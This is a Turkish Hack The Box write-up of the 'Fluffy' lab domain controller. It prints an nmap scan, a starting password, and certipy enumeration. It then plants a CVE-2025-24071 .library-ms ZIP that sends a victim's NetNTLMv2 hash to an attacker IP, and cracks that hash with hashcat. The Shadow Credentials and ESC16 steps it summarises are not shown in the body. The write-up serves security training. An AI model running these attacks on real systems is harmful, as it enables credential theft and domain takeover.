---
title: "Hack The Box — Fluffy Writeup"
date: "2026-12-11"
tags: ["Active Directory", "CVE-2025-24071", ".library-ms", "NetNTLMv2 Relay/Capture", "GenericAll", "Shadow Credentials", "ADCS", "ESC16", "UPN Manipulation", "Kerberos Clock Skew", "CRTP"]
excerpt: "Yazılabilir bir SMB paylaşımına bırakılan kötü niyetli bir .library-ms dosyasıyla (CVE-2025-24071) bir kullanıcının NetNTLMv2 hash'inin sızdırılması; BloodHound ile çıkarılan GenericAll zinciriyle servis hesaplarının Shadow Credentials saldırısıyla ele geçirilmesi ve AD CS ESC16 (Security Extension disabled) zafiyeti üzerinden ca_svc'nin UPN'i Administrator olarak değiştirilip Domain Admin olunan tam Active Directory saldırı zinciri."
read: "17 dk"
---

> Bu rapor, angajman sırasında toplanan gerçek komut/çıktı loglarından derlenmiştir. Hiçbir hash, payload veya çıktı kısaltılmamıştır. Sadece anlamsız tekrar denemeleri (örn. aynı grup ekleme komutunun iki kez çalıştırılması, UPN'in geçici olarak geri alınıp tekrar değiştirilmesi) kısaca not düşülmüş, asıl başarılı zincir tüm detaylarıyla korunmuştur.

---

## 1. Executive Summary

Bu değerlendirmede `fluffy.htb` Active Directory ortamına, gerçek hayattaki AD pentestlerinde olduğu gibi **düşük yetkili bir kullanıcı kimlik bilgisiyle** (`j.fleischman`) başlanmış ve **Domain Controller üzerinde Administrator yetkisi** elde edilerek test tamamlanmıştır.

Saldırı zinciri, `j.fleischman`'ın yazma yetkisi olduğu bir SMB paylaşımında (`IT`) bulunan bir yama duyurusu PDF'inin incelenmesiyle başlamıştır. PDF'te listelenen CVE'ler araştırıldığında, **CVE-2025-24071** adlı bir Windows Explorer zafiyetinin bu ortamda istismar edilebilir olduğu görülmüştür: kötü niyetli bir **`.library-ms`** dosyası içeren bir ZIP arşivi paylaşıma bırakılmış, dosya IT personeli tarafından görüntülendiğinde Windows Explorer otomatik olarak saldırgan kontrolündeki bir SMB sunucusuna kimlik doğrulama isteği göndermiş ve **`p.agila`** kullanıcısının NetNTLMv2 hash'i yakalanıp kırılmıştır. BloodHound analizinde `p.agila`'nın, **`SERVICE ACCOUNT MANAGERS`** grubu üyeliği üzerinden **`SERVICE ACCOUNTS`** grubuna **GenericAll** yetkisine sahip olduğu görülmüş; bu yetkiyle kendimizi servis hesapları grubuna ekleyip grup üyesi `winrm_svc` ve `ca_svc` hesaplarına **Shadow Credentials** saldırısı uygulanarak NT hash'leri elde edilmiştir. `winrm_svc` ile WinRM erişimi sağlanıp User Flag alınmıştır. `ca_svc`'nin **Cert Publishers** grubu üyeliği incelendiğinde, Certificate Authority'de **ESC16** (Security Extension disabled) zafiyeti tespit edilmiş; bu zafiyet sayesinde `ca_svc`'nin kendi **UPN**'i `administrator` olarak değiştirilmiş, `User` şablonundan alınan sertifika ile **Administrator** kimliğine bürünülerek Domain Admin erişimi sağlanmıştır.

**Kritiklik:** Kritik — zincir, hiçbir bellek bozulması tabanlı exploit kullanılmadan; yalnızca **yazılabilir bir dosya paylaşımı, bir istemci tarafı zafiyeti (CVE-2025-24071), yanlış yapılandırılmış grup ACL'leri ve AD CS Security Extension yanlış yapılandırması (ESC16)** üzerinden Domain Admin'e ulaşıyor.

---

## 2. Scope & Target Bilgisi

| Alan | Değer |
|---|---|
| Hedef | `DC01.fluffy.htb` |
| IP | `10.129.147.102` |
| Domain | `fluffy.htb` |
| İşletim Sistemi | Windows Server 2019 (Build 17763) |
| Rolü | Domain Controller + AD CS (Certificate Authority) |
| Başlangıç Erişimi | `j.fleischman` / `J0elTHEM4n1990!` (düşük yetkili domain kullanıcısı) |

---

## 3. Attack Narrative (Saldırı Zinciri Özeti)

```text
J.FLEISCHMAN (başlangıç kimlik bilgisi)
   │ IT paylaşımına READ,WRITE erişimi
   ▼
Upgrade_Notice.pdf keşfedildi → CVE listesi
   │ CVE-2025-24071 araştırması
   ▼
Kötü niyetli .library-ms (exploit.zip) IT paylaşımına yüklendi
   │ Responder/SMB listener ile NetNTLMv2 hash yakalandı
   ▼
P.AGILA (hashcat → "prometheusx-303")
   │ MemberOf → SERVICE ACCOUNT MANAGERS
   │ GenericAll → SERVICE ACCOUNTS (grup)
   ▼
p.agila kendini SERVICE ACCOUNTS grubuna ekledi
   │ Grup üyeleri: winrm_svc, ca_svc, ldap_service
   ▼
Shadow Credentials (certipy-ad shadow auto)
   ├──> winrm_svc NT hash → evil-winrm → USER FLAG
   └──> ca_svc NT hash
   │ ca_svc ∈ Cert Publishers
   ▼
certipy-ad find -vulnerable → ESC16 (Security Extension disabled)
   │ ca_svc'nin kendi UPN'i "administrator" olarak değiştirildi
   ▼
certipy-ad req -template User → administrator.pfx (UPN: administrator)
   │ certipy-ad auth -pfx
   ▼
Administrator NT hash → evil-winrm → ROOT FLAG
```

---

## 4. Findings & Evidence (Teknik Bulgular ve Kanıtlar)

### 4.1 Keşif

```bash
nmap -sV -sC -p- --min-rate 5000 10.129.147.102 -oN nmap.txt
```

```text
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-11 05:09 -0500
Nmap scan report for 10.129.147.102
Host is up (0.22s latency).
Not shown: 65516 filtered tcp ports (no-response)
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-11 17:10:26Z)
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: fluffy.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC01.fluffy.htb, DNS:fluffy.htb, DNS:FLUFFY
| Not valid before: 2026-04-30T16:09:59
|_Not valid after:  2106-04-30T16:09:59
|_ssl-date: 2026-12-11T17:11:59+00:00; +7h00m02s from scanner time.
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: fluffy.htb, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-11T17:11:57+00:00; +7h00m02s from scanner time.
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC01.fluffy.htb, DNS:fluffy.htb, DNS:FLUFFY
| Not valid before: 2026-04-30T16:09:59
|_Not valid after:  2106-04-30T16:09:59
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: fluffy.htb, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-11T17:11:59+00:00; +7h00m02s from scanner time.
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC01.fluffy.htb, DNS:fluffy.htb, DNS:FLUFFY
| Not valid before: 2026-04-30T16:09:59
|_Not valid after:  2106-04-30T16:09:59
3269/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: fluffy.htb, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-11T17:11:57+00:00; +7h00m02s from scanner time.
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC01.fluffy.htb, DNS:fluffy.htb, DNS:FLUFFY
| Not valid before: 2026-04-30T16:09:59
|_Not valid after:  2106-04-30T16:09:59
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        .NET Message Framing
49667/tcp open  msrpc         Microsoft Windows RPC
49689/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49690/tcp open  msrpc         Microsoft Windows RPC
49698/tcp open  msrpc         Microsoft Windows RPC
49706/tcp open  msrpc         Microsoft Windows RPC
49716/tcp open  msrpc         Microsoft Windows RPC
49748/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows
```

**Yorum:** Klasik Domain Controller portları (88, 389, 445, 5985) açık. SSL sertifikasında `DC01.fluffy.htb`, `fluffy.htb`, `FLUFFY` SAN'ları görünüyor; bu bilgileri ileride `/etc/hosts` çözümlemesinde kullanacağız.

**SMB paylaşımlarının listelenmesi:**

```bash
nxc smb 10.129.147.102 -u 'j.fleischman' -p 'J0elTHEM4n1990!' --shares
```
```text
SMB         10.129.147.102  445    DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:fluffy.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.147.102  445    DC01             [+] fluffy.htb\j.fleischman:J0elTHEM4n1990! 
SMB         10.129.147.102  445    DC01             [*] Enumerated shares
SMB         10.129.147.102  445    DC01             Share           Permissions     Remark
SMB         10.129.147.102  445    DC01             -----           -----------     ------
SMB         10.129.147.102  445    DC01             ADMIN$                          Remote Admin
SMB         10.129.147.102  445    DC01             C$                              Default share
SMB         10.129.147.102  445    DC01             IPC$            READ            Remote IPC
SMB         10.129.147.102  445    DC01             IT              READ,WRITE      
SMB         10.129.147.102  445    DC01             NETLOGON        READ            Logon server share 
SMB         10.129.147.102  445    DC01             SYSVOL          READ            Logon server share 
```

**Dikkat çeken detay:** `IT` paylaşımında `j.fleischman`'ın hem **READ hem WRITE** yetkisi var. Bu, yalnızca dosya okumakla kalmayıp, bu paylaşıma kendi dosyalarımızı da yükleyebileceğimiz anlamına geliyor — ileride CVE-2025-24071 sömürüsünde tam olarak bunu kullanacağız.

**Paylaşım içeriğinin incelenmesi ve dosyaların indirilmesi:**

```bash
smbclient //10.129.147.102/IT -U 'j.fleischman%J0elTHEM4n1990!'
```
```text
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Fri Dec 11 12:19:40 2026
  ..                                  D        0  Fri Dec 11 12:19:40 2026
  Everything-1.4.1.1026.x64           D        0  Fri Apr 18 11:08:44 2025
  Everything-1.4.1.1026.x64.zip       A  1827464  Fri Apr 18 11:04:05 2025
  KeePass-2.58                        D        0  Fri Apr 18 11:08:38 2025
  KeePass-2.58.zip                    A  3225346  Fri Apr 18 11:03:17 2025
  Upgrade_Notice.pdf                  A   169963  Sat May 17 10:31:07 2025

		5842943 blocks of size 4096. 1859942 blocks available
smb: \> mget *
Get file Everything-1.4.1.1026.x64.zip? 
Get file KeePass-2.58.zip? 
Get file Upgrade_Notice.pdf? y
getting file \Upgrade_Notice.pdf of size 169963 as Upgrade_Notice.pdf (116.2 KiloBytes/sec) (average 116.2 KiloBytes/sec)
smb: \> mget *
Get file Everything-1.4.1.1026.x64.zip? y
getting file \Everything-1.4.1.1026.x64.zip of size 1827464 as Everything-1.4.1.1026.x64.zip (688.0 KiloBytes/sec) (average 485.0 KiloBytes/sec)
Get file KeePass-2.58.zip? y
getting file \KeePass-2.58.zip of size 3225346 as KeePass-2.58.zip (1174.4 KiloBytes/sec) (average 760.8 KiloBytes/sec)
Get file Upgrade_Notice.pdf? y
getting file \Upgrade_Notice.pdf of size 169963 as Upgrade_Notice.pdf (325.4 KiloBytes/sec) (average 730.0 KiloBytes/sec)
smb: \> exit
```

**Yorum:** `Everything` ve `KeePass` kurulum paketleri dışında, en ilginç dosya **`Upgrade_Notice.pdf`** — bu bir IT departmanı yama duyurusu ve içinde CVE listesi barındırıyor olabilir. İnceliyoruz.

---

### 4.2 AD CS'in İlk Taranması (Henüz Sonuç Vermedi)

Paralel olarak ortamda AD CS olup olmadığını kontrol ediyoruz:

```bash
nxc ldap 10.129.147.102 -u 'j.fleischman' -p 'J0elTHEM4n1990!' -M adcs
```
```text
LDAP        10.129.147.102  389    DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:fluffy.htb) (signing:None) (channel binding:Never) 
LDAP        10.129.147.102  389    DC01             [+] fluffy.htb\j.fleischman:J0elTHEM4n1990! 
ADCS        10.129.147.102  389    DC01             [*] Starting LDAP search with search filter '(objectClass=pKIEnrollmentService)'
ADCS        10.129.147.102  389    DC01             Found PKI Enrollment Server: DC01.fluffy.htb
ADCS        10.129.147.102  389    DC01             Found CN: fluffy-DC01-CA
```

AD CS kurulu — `fluffy-DC01-CA`. `j.fleischman` kimliğiyle zafiyet taraması yapıyoruz:

```bash
certipy-ad find -u j.fleischman -p 'J0elTHEM4n1990!' -vulnerable -stdout -dc-ip 10.129.147.102
```
```text
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 33 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 11 enabled certificate templates
[*] Finding issuance policies
[*] Found 14 issuance policies
[*] Found 0 OIDs linked to templates
[*] Retrieving CA configuration for 'fluffy-DC01-CA' via RRP
[!] Failed to connect to remote registry. Service should be starting now. Trying again...
[*] Successfully retrieved CA configuration for 'fluffy-DC01-CA'
[*] Checking web enrollment for CA 'fluffy-DC01-CA' @ 'DC01.fluffy.htb'
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[*] Enumeration output:
Certificate Authorities
  0
    CA Name                             : fluffy-DC01-CA
    DNS Name                            : DC01.fluffy.htb
    Certificate Subject                 : CN=fluffy-DC01-CA, DC=fluffy, DC=htb
    Certificate Serial Number           : 3150FA7E60CE28AD4DAE41A1B61D8874
    Certificate Validity Start          : 2025-04-17 16:00:16+00:00
    Certificate Validity End            : 3024-04-17 16:12:16+00:00
    Web Enrollment
      HTTP
        Enabled                         : False
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Disabled Extensions                 : 1.3.6.1.4.1.311.25.2
    Permissions
      Owner                             : FLUFFY.HTB\Administrators
      Access Rights
        ManageCa                        : FLUFFY.HTB\Domain Admins
                                          FLUFFY.HTB\Enterprise Admins
                                          FLUFFY.HTB\Administrators
        ManageCertificates              : FLUFFY.HTB\Domain Admins
                                          FLUFFY.HTB\Enterprise Admins
                                          FLUFFY.HTB\Administrators
        Enroll                          : FLUFFY.HTB\Cert Publishers
                                          FLUFFY.HTB\Administrators
        Read                            : FLUFFY.HTB\Administrators
Certificate Templates                   : [!] Could not find any certificate templates
```

**Yorum:** `j.fleischman`'ın enrollment hakkı olan bir şablon yok, bu yüzden "Certificate Templates: Could not find any" çıkıyor. `-vulnerable` bayrağının mantığı yalnızca enroll edebildiğimiz şablonları göstermek olduğundan, bayrağı kaldırarak **tüm** CA/şablon bilgisini (ownership, izinler dahil) çekiyoruz:

```bash
certipy-ad find -u j.fleischman -p 'J0elTHEM4n1990!' -vulnerable -dc-ip 10.129.147.102
```
```text
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 33 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 11 enabled certificate templates
[*] Finding issuance policies
[*] Found 14 issuance policies
[*] Found 0 OIDs linked to templates
[*] Retrieving CA configuration for 'fluffy-DC01-CA' via RRP
[*] Successfully retrieved CA configuration for 'fluffy-DC01-CA'
[*] Checking web enrollment for CA 'fluffy-DC01-CA' @ 'DC01.fluffy.htb'
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[*] Saving text output to '20261211052437_Certipy.txt'
[*] Wrote text output to '20261211052437_Certipy.txt'
[*] Saving JSON output to '20261211052437_Certipy.json'
[*] Wrote JSON output to '20261211052437_Certipy.json'
```

```bash
cat 20261211052437_Certipy.json 20261211052437_Certipy.txt
```
```text
{
  "Certificate Authorities": {
    "0": {
      "CA Name": "fluffy-DC01-CA",
      "DNS Name": "DC01.fluffy.htb",
      "Certificate Subject": "CN=fluffy-DC01-CA, DC=fluffy, DC=htb",
      "Certificate Serial Number": "3150FA7E60CE28AD4DAE41A1B61D8874",
      "Certificate Validity Start": "2025-04-17 16:00:16+00:00",
      "Certificate Validity End": "3024-04-17 16:12:16+00:00",
      "Web Enrollment": {
        "http": {
          "enabled": false
        },
        "https": {
          "enabled": false,
          "channel_binding": null
        }
      },
      "User Specified SAN": "Disabled",
      "Request Disposition": "Issue",
      "Enforce Encryption for Requests": "Enabled",
      "Active Policy": "CertificateAuthority_MicrosoftDefault.Policy",
      "Disabled Extensions": [
        "1.3.6.1.4.1.311.25.2"
      ],
      "Permissions": {
        "Owner": "FLUFFY.HTB\\Administrators",
        "Access Rights": {
          "1": [
            "FLUFFY.HTB\\Domain Admins",
            "FLUFFY.HTB\\Enterprise Admins",
            "FLUFFY.HTB\\Administrators"
          ],
          "2": [
            "FLUFFY.HTB\\Domain Admins",
            "FLUFFY.HTB\\Enterprise Admins",
            "FLUFFY.HTB\\Administrators"
          ],
          "512": [
            "FLUFFY.HTB\\Cert Publishers",
            "FLUFFY.HTB\\Administrators"
          ],
          "256": [
            "FLUFFY.HTB\\Administrators"
          ]
        }
      }
    }
  },
  "Certificate Templates": "[!] Could not find any certificate templates"
}Certificate Authorities
  0
    CA Name                             : fluffy-DC01-CA
    DNS Name                            : DC01.fluffy.htb
    Certificate Subject                 : CN=fluffy-DC01-CA, DC=fluffy, DC=htb
    Certificate Serial Number           : 3150FA7E60CE28AD4DAE41A1B61D8874
    Certificate Validity Start          : 2025-04-17 16:00:16+00:00
    Certificate Validity End            : 3024-04-17 16:12:16+00:00
    Web Enrollment
      HTTP
        Enabled                         : False
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Disabled Extensions                 : 1.3.6.1.4.1.311.25.2
    Permissions
      Owner                             : FLUFFY.HTB\Administrators
      Access Rights
        ManageCa                        : FLUFFY.HTB\Domain Admins
                                          FLUFFY.HTB\Enterprise Admins
                                          FLUFFY.HTB\Administrators
        ManageCertificates              : FLUFFY.HTB\Domain Admins
                                          FLUFFY.HTB\Enterprise Admins
                                          FLUFFY.HTB\Administrators
        Enroll                          : FLUFFY.HTB\Cert Publishers
                                          FLUFFY.HTB\Administrators
        Read                            : FLUFFY.HTB\Administrators
Certificate Templates                   : [!] Could not find any certificate templates
```

**Önemli bulgu (ileride kullanılacak):** `Disabled Extensions: 1.3.6.1.4.1.311.25.2` satırı. Bu OID, **`szOID_NTDS_CA_SECURITY_EXT`** yani sertifikalara eklenen SID güvenlik uzantısına karşılık geliyor ve bu CA'da **devre dışı bırakılmış**. Şu anda `j.fleischman` ile hiçbir şablona enroll edemediğimiz için bunu istismar edemiyoruz, ama bu bilgiyi not alıyoruz — ESC16'nın ön koşulu tam olarak bu.

**BloodHound ile genel ACL taraması (bu aşamada dışa dönük ilginç bir yol bulunamadı):**

```bash
bloodhound-python -ns 10.129.147.102 -u 'j.fleischman' -p 'J0elTHEM4n1990!' -d fluffy.htb -c all --zip
```
```text
INFO: BloodHound.py for BloodHound LEGACY (BloodHound 4.2 and 4.3)
INFO: Found AD domain: fluffy.htb
INFO: Getting TGT for user
WARNING: Failed to get Kerberos TGT. Falling back to NTLM authentication. Error: Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)
INFO: Connecting to LDAP server: dc01.fluffy.htb
INFO: Testing resolved hostname connectivity dead:beef::4adc:ac6d:4ba1:50db
INFO: Trying LDAP connection to dead:beef::4adc:ac6d:4ba1:50db
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 1 computers
INFO: Connecting to LDAP server: dc01.fluffy.htb
INFO: Testing resolved hostname connectivity dead:beef::4adc:ac6d:4ba1:50db
INFO: Trying LDAP connection to dead:beef::4adc:ac6d:4ba1:50db
INFO: Found 10 users
INFO: Found 54 groups
INFO: Found 3 gpos
INFO: Found 1 ous
INFO: Found 19 containers
INFO: Found 0 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: DC01.fluffy.htb
INFO: Done in 00M 31S
INFO: Compressing output into 20261211052642_bloodhound.zip
```

`j.fleischman`'dan başlayan dışa dönük ilginç bir ACL yolu bulunamadı. Bu, saldırı yüzeyinin AD ACL'lerinden ziyade dosya paylaşımındaki PDF'e kaydığını gösteriyor — şimdi oraya odaklanıyoruz.

---

### 4.3 Bulgu #1 — Upgrade_Notice.pdf: Yama Duyurusundan CVE Sızıntısı

```bash
xdg-open "Upgrade_Notice.pdf"
```

PDF içeriği:

```text
FLUFFY
Patch Announcement: Mandatory Timeslot Booking for Critical
Updates
Audience: IT Department
Multiple high-impact vulnerabilities have been publicly disclosed. All administrators are
instructed to schedule a maintenance timeslot to upgrade all the systems in accordance
with internal security policy.
Upgrades must be completed within the defined change window to reduce the risk of
exploitation and maintain compliance with patching requirements.
Upgrade Process
Book a timeslot through the IT change management system.
Schedule must be confirmed before applying any updates.
Confirm completion and validate system stability after patching.
Recent Vulnerabilities
CVE ID                  Severity
CVE-2025-24996           Critical
CVE-2025-24071           Critical
CVE-2025-46785           High
CVE-2025-29968           High
CVE-2025-21193           Medium
CVE-2025-3445            Low
```

**Yorum:** Bu PDF, IT departmanına gönderilmiş bir yama duyurusu ve içinde henüz yamalanmamış olabilecek CVE'lerin listesi var. Bu, box tasarımının bir parçası olarak bize doğrudan hangi zafiyetleri araştırmamız gerektiğini söylüyor. Listedeki CVE'leri tek tek araştırıyoruz; en dikkat çekici olanı **CVE-2025-24071**.

---

### 4.4 Bulgu #2 — CVE-2025-24071: `.library-ms` ile NetNTLMv2 Hash Sızıntısı

**Zafiyetin mekaniği:** Bu zafiyet, içinde kötü niyetli bir `.library-ms` dosyası bulunan bir ZIP arşivi açıldığında (veya Windows Explorer dosyayı önizlediğinde), Explorer'ın otomatik olarak saldırganın kontrolündeki bir SMB sunucusuna kimlik doğrulama isteği göndermesine neden oluyor. Bu istek, kurbanın **NetNTLMv2 hash'ini** saldırgana sızdırıyor — klasik bir coerced authentication / NTLM relay hazırlık vektörü, ancak burada kullanıcı etkileşimi (dosyayı açma/önizleme) tetikleyici.

**Public PoC'un klonlanması:**

```bash
git clone https://github.com/Abdelrahman0Sayed/CVE-2025-24071.git
cd CVE-2025-24071
```
```text
Cloning into 'CVE-2025-24071'...
remote: Enumerating objects: 11, done.
remote: Counting objects: 100% (11/11), done.
remote: Compressing objects: 100% (10/10), done.
remote: Total 11 (delta 1), reused 4 (delta 0), pack-reused 0 (from 0)
Receiving objects: 100% (11/11), 16.39 MiB | 11.20 MiB/s, done.
Resolving deltas: 100% (1/1), done.
```

```bash
ls
```
```text
exploit.py  PoC.mp4  README.md
```

**Exploit payload'ının oluşturulması:**

```bash
python3 exploit.py
```
```text

 ██████╗██╗   ██╗███████╗    ██████╗  ██████╗ ██████╗ ███████╗      ██████╗ ██╗  ██╗ ██████╗ ███████╗ ██╗
██╔════╝██║   ██║██╔════╝    ╚════██╗██╔═████╗╚════██╗██╔════╝      ╚════██╗██║  ██║██╔═████╗╚════██║███║
██║     ██║   ██║█████╗█████╗ █████╔╝██║██╔██║ █████╔╝███████╗█████╗ █████╔╝███████║██║██╔██║    ██╔╝╚██║
██║     ╚██╗ ██╔╝██╔══╝╚════╝██╔═══╝ ████╔╝██║██╔═══╝ ╚════██║╚════╝██╔═══╝ ╚════██║████╔╝██║   ██╔╝  ██║
╚██████╗ ╚████╔╝ ███████╗    ███████╗╚██████╔╝███████╗███████║      ███████╗     ██║╚██████╔╝   ██║   ██║
 ╚═════╝  ╚═══╝  ╚══════╝    ╚══════╝ ╚═════╝ ╚══════╝╚══════╝      ╚══════╝     ╚═╝ ╚═════╝    ╚═╝   ╚═╝
                                                                                                         
███╗   ██╗██╗   ██╗██╗  ██╗ ██████╗ ██████╗       ██████╗  ██████╗  ██████╗                              
████╗  ██║╚██╗ ██╔╝╚██╗██╔╝██╔═████╗██╔══██╗      ██╔══██╗██╔═══██╗██╔════╝                              
██╔██╗ ██║ ╚████╔╝  ╚███╔╝ ██║██╔██║██████╔╝█████╗██████╔╝██║   ██║██║                                   
██║╚██╗██║  ╚██╔╝   ██╔██╗ ████╔╝██║██╔══██╗╚════╝██╔═══╝ ██║   ██║██║                                   
██║ ╚████║   ██║   ██╔╝ ██╗╚██████╔╝██║  ██║      ██║     ╚██████╔╝╚██████╗                              
╚═╝  ╚═══╝   ╚═╝   ╚═╝  ╚═╝ ╚═════╝ ╚═╝  ╚═╝      ╚═╝      ╚═════╝  ╚═════╝                              
 
Enter the attacker's IP: 10.10.14.24
[+] Exploit Generation on progress......
Exploit Generated Successfully
```

```bash
ls
```
```text
exploit.py  exploit.zip  Nyx0rPoC.library-ms  PoC.mp4  README.md
```

**Payload'ın IT paylaşımına yazma yetkimizi kullanarak bırakılması:**

```bash
smbclient //10.129.147.102/IT -U 'j.fleischman%J0elTHEM4n1990!'
```
```text
Try "help" to get a list of possible commands.
smb: \> put exploit.zip
putting file exploit.zip as \exploit.zip (0.9 kB/s) (average 0.9 kB/s)
smb: \> ^C
```

Payload yüklendikten kısa bir süre sonra (IT personelinin paylaşımı periyodik kontrol ettiği/dosyayı görüntülediği senaryo gereği), dinleyicimizde (Responder/SMB listener) aşağıdaki NTLMv2 hash yakalandı:

```text
[SMB] NTLMv2-SSP Client   : 10.129.147.102
[SMB] NTLMv2-SSP Username : FLUFFY\p.agila
[SMB] NTLMv2-SSP Hash     : p.agila::FLUFFY:a51f1f88b7e2eb4f:454F490853E4A72EB80A7303BBBE1382:01010000000000008013E9BB3189DD011A1F1ED67337493B000000000200080034004A003800470001001E00570049004E002D003300570041004D00500051004300570053004400320004003400570049004E002D003300570041004D0050005100430057005300440032002E0034004A00380047002E004C004F00430041004C000300140034004A00380047002E004C004F00430041004C000500140034004A00380047002E004C004F00430041004C00070008008013E9BB3189DD01060004000200000008003000300000000000000001000000002000005C395082E96DF54709D17EC0DBE2F3BA00D0FF9D4A826177EF337059249E0D110A001000000000000000000000000000000000000900200063006900660073002F00310030002E00310030002E00310034002E00320034000000000000000000
```

**Etki:** `p.agila` kullanıcısının NetNTLMv2 hash'i, hiçbir kimlik bilgisi girilmeden, yalnızca bir dosyanın görüntülenmesini tetikleyerek sızdırıldı.

**Hash'in kırılması:**

```bash
echo 'p.agila::FLUFFY:a51f1f88b7e2eb4f:454F490853E4A72EB80A7303BBBE1382:01010000000000008013E9BB3189DD011A1F1ED67337493B000000000200080034004A003800470001001E00570049004E002D003300570041004D00500051004300570053004400320004003400570049004E002D003300570041004D0050005100430057005300440032002E0034004A00380047002E004C004F00430041004C000300140034004A00380047002E004C004F00430041004C000500140034004A00380047002E004C004F00430041004C00070008008013E9BB3189DD01060004000200000008003000300000000000000001000000002000005C395082E96DF54709D17EC0DBE2F3BA00D0FF9D4A826177EF337059249E0D110A001000000000000000000000000000000000000900200063006900660073002F00310030002E00310030002E00310034002E00320034000000000000000000' > p_agila_hash.txt
```

```bash
hashcat -m 5600 p_agila_hash.txt /usr/share/wordlists/rockyou.txt
```
```text
hashcat (v7.1.2) starting

OpenCL API (OpenCL 3.0 PoCL 7.1+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 21.1.8, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]
====================================================================================================================================================
* Device #01: cpu-haswell-12th Gen Intel(R) Core(TM) i5-12400F, 1872/3745 MB (1872 MB allocatable), 4MCU

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 256
Minimum salt length supported by kernel: 0
Maximum salt length supported by kernel: 256

Hashes: 1 digests; 1 unique digests, 1 unique salts
Bitmaps: 16 bits, 65536 entries, 0x0000ffff mask, 262144 bytes, 5/13 rotates
Rules: 1

Optimizers applied:
* Zero-Byte
* Not-Iterated
* Single-Hash
* Single-Salt

ATTENTION! Pure (unoptimized) backend kernels selected.
Pure kernels can crack longer passwords, but drastically reduce performance.
If you want to switch to optimized kernels, append -O to your commandline.
See the above message to find out about the exact limits.

Watchdog: Temperature abort trigger set to 90c

Host memory allocated for this attack: 513 MB (1352 MB free)

Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344385
* Bytes.....: 139921507
* Keyspace..: 14344385

P.AGILA::FLUFFY:a51f1f88b7e2eb4f:454f490853e4a72eb80a7303bbbe1382:01010000000000008013e9bb3189dd011a1f1ed67337493b000000000200080034004a003800470001001e00570049004e002d003300570041004d00500051004300570053004400320004003400570049004e002d003300570041004d0050005100430057005300440032002e0034004a00380047002e004c004f00430041004c000300140034004a00380047002e004c004f00430041004c000500140034004a00380047002e004c004f00430041004c00070008008013e9bb3189dd01060004000200000008003000300000000000000001000000002000005c395082e96df54709d17ec0dbe2f3ba00d0ff9d4a826177ef337059249e0d110a001000000000000000000000000000000000000900200063006900660073002f00310030002e00310030002e00310034002e00320034000000000000000000:prometheusx-303

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 5600 (NetNTLMv2)
Hash.Target......: P.AGILA::FLUFFY:a51f1f88b7e2eb4f:454f490853e4a72eb8...000000
Time.Started.....: Fri Dec 11 05:39:29 2026 (4 secs)
Time.Estimated...: Fri Dec 11 05:39:33 2026 (0 secs)
Kernel.Feature...: Pure Kernel (password length 0-256 bytes)
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........:  1125.5 kH/s (1.77ms) @ Accel:1024 Loops:1 Thr:1 Vec:8
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 4517888/14344385 (31.50%)
Rejected.........: 0/4517888 (0.00%)
Restore.Point....: 4513792/14344385 (31.47%)
Restore.Sub.#01..: Salt:0 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#01...: prrprr -> progree
Hardware.Mon.#01.: Util: 52%

Started: Fri Dec 11 05:39:28 2026
Stopped: Fri Dec 11 05:39:34 2026
```

